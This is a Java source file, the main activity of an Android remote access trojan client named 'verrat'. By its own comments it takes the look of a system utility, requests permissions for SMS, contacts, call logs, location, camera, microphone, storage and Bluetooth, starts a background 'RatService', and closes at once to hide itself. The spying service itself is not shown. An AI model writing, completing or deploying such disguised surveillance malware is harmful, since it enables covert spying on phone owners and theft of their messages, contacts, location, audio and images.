package com.verrat.client;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import com.verrat.client.service.RatService;

import java.util.ArrayList;
import java.util.List;

/**
 * MainActivity: requests all required permissions, then starts RatService.
 * Icon and label are set to look like a system utility.
 * Closes immediately after launching the service.
 */
public class MainActivity extends Activity {

    private static final int REQ_PERMS = 1001;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        List<String> missing = getMissingPermissions();
        if (missing.isEmpty()) {
            startRatService();
        } else {
            ActivityCompat.requestPermissions(this,
                missing.toArray(new String[0]), REQ_PERMS);
        }
    }

    private List<String> getMissingPermissions() {
        List<String> perms = new ArrayList<>();
        // Always-needed permissions
        String[] base = {
            Manifest.permission.READ_SMS,
            Manifest.permission.SEND_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.CALL_PHONE,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
        };
        for (String p : base) addIfMissing(perms, p);

        // Storage — split on API level
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.TIRAMISU) {
            addIfMissing(perms, Manifest.permission.READ_EXTERNAL_STORAGE);
            addIfMissing(perms, Manifest.permission.WRITE_EXTERNAL_STORAGE);
        }

        // Bluetooth scan/connect permissions only exist on API 31+
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            addIfMissing(perms, Manifest.permission.BLUETOOTH_SCAN);
            addIfMissing(perms, Manifest.permission.BLUETOOTH_CONNECT);
        }

        return perms;
    }

    private void addIfMissing(List<String> list, String perm) {
        if (ContextCompat.checkSelfPermission(this, perm)
                != PackageManager.PERMISSION_GRANTED) {
            list.add(perm);
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode,
            String[] permissions, int[] grantResults) {
        if (requestCode == REQ_PERMS) {
            startRatService();
        }
    }

    private void startRatService() {
        Intent intent = new Intent(this, RatService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(intent);
        } else {
            startService(intent);
        }
        finish();
    }
}
